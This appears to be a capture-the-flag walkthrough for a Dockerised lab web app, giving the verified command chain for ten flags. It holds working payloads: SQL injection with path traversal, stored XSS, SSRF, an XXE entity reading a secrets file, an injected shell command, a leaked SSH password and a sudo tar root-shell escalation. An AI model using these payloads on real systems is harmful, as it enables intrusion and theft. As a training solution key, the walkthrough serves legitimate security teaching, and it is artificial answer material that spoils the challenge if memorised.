# Build Five: Integrations Push — live walkthrough

Verified for real on 2026-12-17: provisioned a real instance through
`ctf-orchestrator` (`docker` backend) with a throwaway `team_secret`,
walked every stage via genuine exploitation, and cross-checked all 10
flag values against the platform's HMAC formula. **No bugs found;
nothing changed.**

## Full verified chain

```
docker run -d -e CTF_SECRET=<team_secret> -p 5000:5000 -p 22:22 ctf-boxes/palimpsest-expert-integrationspush:latest
```

**Flag 1** — info disclosure/IDOR/CORS refresher:
```
curl http://<host>:5000/api/integration-account/2
# -> leaks admin_token, internal_integrations_token, sync_svc's SSH password
```

**Flag 2** — SQLi (UNION) leaks a stored path, chained into path
traversal, pointed at a disguised non-image upload:
```
curl -G http://<host>:5000/search-integrations --data-urlencode \
  "q=%zzz' UNION SELECT 999,path,path FROM integration_exports-- "
curl "http://<host>:5000/download?file=/app/static/uploads/seller_1_catalog-icon.png.html"   # Flag 2
```

**Flag 3** — business-logic flaw (client-trusted credits, must go
non-negative) gates a CSRF-able "verify seller" action, which in turn
unlocks a stored-XSS exfil target:
```
curl -X POST http://<host>:5000/integrations/credits-adjust -H "Content-Type: application/json" \
  -d '{"seller_id": 1, "items": [{"price": 1, "qty": 10}]}'
curl "http://<host>:5000/admin/verify-seller?seller_id=1" -b "admin_token=integrations-admin-review-9f2d"
curl -X POST http://<host>:5000/product/1/review \
  --data-urlencode "author=attacker" \
  --data-urlencode "body=<script>document.getElementById('exfil-slot').textContent=(document.getElementById('admin-secret')||{}).textContent||'none';</script>"
curl -X POST http://<host>:5000/admin/run-review-bot -b "admin_token=integrations-admin-review-9f2d" -d "product_id=1"
curl http://<host>:5000/admin/bot-result -b "admin_token=integrations-admin-review-9f2d"   # Flag 3
```

**Flag 4** — SSRF against a loopback-only control plane (port 8600,
never published), using the auth token leaked by Flag 1:
```
curl -X POST http://<host>:5000/integrations/verify-webhook -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:8600/internal/integrations-status?auth=intg-ctrl-plane-f81c9a"}'   # Flag 4
```

**Flag 5** — XXE in the bulk catalog-sync importer (same upload
endpoint as Flag 2, different form field — `catalog` instead of
`image`):
```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///app/data/integration_secrets.txt">]>
<root><name>&xxe;</name></root>
```
```
curl -F "catalog=@xxe.xml;type=text/xml" http://<host>:5000/seller/1/upload-image   # Flag 5, in synced_product_name
```

**Flag 6** — OS command injection in the supplier-ping diagnostic
(`shell=True`, unsanitized host string):
```
curl -X POST http://<host>:5000/integrations/ping-supplier -H "Content-Type: application/json" \
  -d '{"host": "127.0.0.1; cat /app/data/.diagnostics/cmdinj_flag.txt"}'   # Flag 6
```

**Flags 7 & 8** — SSH in with the password leaked via Flag 1's IDOR:
```
ssh sync_svc@<host>   # password: Push2024!
cat user.txt    # Flag 7
cat notes.txt   # Flag 8 + the sudo/tar hint
sudo -l         # (ALL) NOPASSWD: /usr/bin/tar
```

**Flags 9 & 10** — GTFOBins `tar`, checkpoint-exec to a full root
shell:
```
sudo tar -cf /dev/null /root/root.txt --checkpoint=1 --checkpoint-action=exec=/bin/sh
id                                # uid=0(root)
cat /var/log/palimpsest_ops.log   # Flag 9
cat /root/root.txt                # Flag 10
```

All 10 values matched the independently-computed HMAC formula exactly.
